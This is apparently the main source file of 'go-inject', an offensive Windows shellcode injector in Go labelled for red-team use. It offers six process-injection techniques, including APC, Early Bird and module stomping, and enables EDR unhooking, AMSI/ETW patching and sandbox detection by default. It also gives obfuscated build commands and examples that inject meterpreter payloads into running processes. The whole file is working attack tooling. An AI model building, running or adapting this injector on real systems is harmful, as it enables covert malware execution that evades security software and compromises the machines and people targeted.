//go:build windows

// go-inject — Advanced remote process shellcode injector for authorized red team use.
//
// Build (cross-compile from Linux):
//
//	GOOS=windows GOARCH=amd64 CGO_ENABLED=0 \
//	  garble -seed=random -literals build -ldflags="-s -w -H windowsgui" \
//	  -o go-inject.exe ./cmd/go-inject/
//
// Usage:
//
//	go-inject.exe -pid <pid> -f <shellcode.bin> [flags]
//	cat shellcode.bin | go-inject.exe -pid <pid> [flags]
package main

import (
	"flag"
	"fmt"
	"go-inject/internal/evasion"
	"go-inject/internal/injector"
	"go-inject/internal/winsys"
	"io"
	"os"
)

const usage = `go-inject — remote process shellcode injector

Usage:
  go-inject.exe -pid <pid> -f <shellcode.bin> [flags]
  cat shellcode.bin | go-inject.exe -pid <pid> [flags]

Injection techniques:
  -t crt        Classic Remote Thread — alloc+write+protect+NtCreateThreadEx (default)
  -t hijack     Thread Hijack — suspend thread, overwrite RIP, resume
  -t apc        APC Injection — queue APC to all alertable threads
  -t earlybird  Early Bird APC — spawn sacrificial process suspended, inject before EP
  -t stomp      Module Stomp — overwrite loaded DLL .text section in target
  -t section    Shared Section — NtCreateSection+NtMapViewOfSection, no NtWriteVM

Evasion (all enabled by default):
  -no-unhook    Skip ntdll .text restore from \KnownDlls (removes EDR hooks)
  -no-patch     Skip AMSI/ETW/WLDP patching
  -no-check     Skip sandbox/debugger checks (timing, DebugPort, NtGlobalFlag, process count)

Flags:
  -pid <n>      Target process ID (required for all except earlybird)
  -f <path>     Shellcode file (raw binary). Omit to read from stdin.
  -t <name>     Injection technique (default: crt)
  -sacrifice <path>
                Sacrificial process path for earlybird (default: C:\Windows\System32\svchost.exe)
  -no-unhook    Disable ntdll unhooking
  -no-patch     Disable AMSI/ETW/WLDP patches
  -no-check     Disable sandbox/debugger checks

Examples:
  # Classic remote thread into notepad:
  go-inject.exe -pid 1234 -f meterpreter.bin

  # Thread hijack:
  go-inject.exe -pid 1234 -f shell.bin -t hijack

  # APC injection (target must have an alertable thread):
  go-inject.exe -pid 1234 -f shell.bin -t apc

  # Early Bird — spawn svchost.exe and inject before entry point:
  go-inject.exe -f shell.bin -t earlybird

  # Early Bird with custom sacrifice:
  go-inject.exe -f shell.bin -t earlybird -sacrifice C:\Windows\System32\RuntimeBroker.exe

  # Shared section (avoids NtWriteVirtualMemory):
  go-inject.exe -pid 1234 -f shell.bin -t section

  # Module stomp (shellcode runs from existing code region):
  go-inject.exe -pid 1234 -f shell.bin -t stomp

  # Pipe shellcode:
  cat shell.bin | go-inject.exe -pid 1234 -t crt
`

func main() {
	fs := flag.NewFlagSet("go-inject", flag.ExitOnError)

	pidFlag      := fs.Uint("pid",          0,       "Target process ID")
	fileFlag     := fs.String("f",          "",      "Shellcode file (raw binary)")
	techFlag     := fs.String("t",          "crt",   "Injection technique")
	sacrificeFlag := fs.String("sacrifice", `C:\Windows\System32\svchost.exe`, "Sacrificial process for earlybird")
	noUnhook     := fs.Bool("no-unhook",    false,   "Disable ntdll unhooking")
	noPatch      := fs.Bool("no-patch",     false,   "Disable AMSI/ETW/WLDP patches")
	noCheck      := fs.Bool("no-check",     false,   "Disable sandbox/debugger checks")
	helpFlag     := fs.Bool("h",            false,   "Show usage")

	fs.Usage = func() { fmt.Fprint(os.Stderr, usage) }
	fs.Parse(os.Args[1:])

	if *helpFlag {
		fmt.Print(usage)
		return
	}

	// --- Resolve NT syscall numbers (Hell's/Halo's Gate) ---
	winsys.InitSSNs()

	// --- Evasion stack ---
	if !*noUnhook {
		evasion.Unhook()
	}
	if !*noCheck {
		if !evasion.Check() {
			os.Exit(0)
		}
	}
	if !*noPatch {
		evasion.PatchAll()
	}

	// --- Read shellcode ---
	sc, err := readShellcode(*fileFlag)
	if err != nil {
		fmt.Fprintf(os.Stderr, "error reading shellcode: %v\n", err)
		os.Exit(1)
	}
	if len(sc) == 0 {
		fmt.Fprintln(os.Stderr, "error: shellcode is empty")
		os.Exit(1)
	}

	// --- Select technique ---
	var tech injector.Technique
	switch *techFlag {
	case "crt":
		tech = injector.TechCRT
	case "hijack":
		tech = injector.TechHijack
	case "apc":
		tech = injector.TechAPC
	case "earlybird":
		tech = injector.TechEarlyBird
	case "stomp":
		tech = injector.TechStomp
	case "section":
		tech = injector.TechSection
	default:
		fmt.Fprintf(os.Stderr, "unknown technique %q (use: crt|hijack|apc|earlybird|stomp|section)\n", *techFlag)
		os.Exit(1)
	}

	// PID required for all remote techniques except earlybird
	if tech != injector.TechEarlyBird && *pidFlag == 0 {
		fmt.Fprintln(os.Stderr, "error: -pid is required for this technique")
		os.Exit(1)
	}

	opts := injector.Options{
		PID:           uint32(*pidFlag),
		SacrificeProc: *sacrificeFlag,
	}

	if err := injector.Inject(sc, tech, opts); err != nil {
		fmt.Fprintf(os.Stderr, "injection error: %v\n", err)
		os.Exit(1)
	}
}

func readShellcode(path string) ([]byte, error) {
	if path != "" {
		return os.ReadFile(path)
	}
	return io.ReadAll(os.Stdin)
}
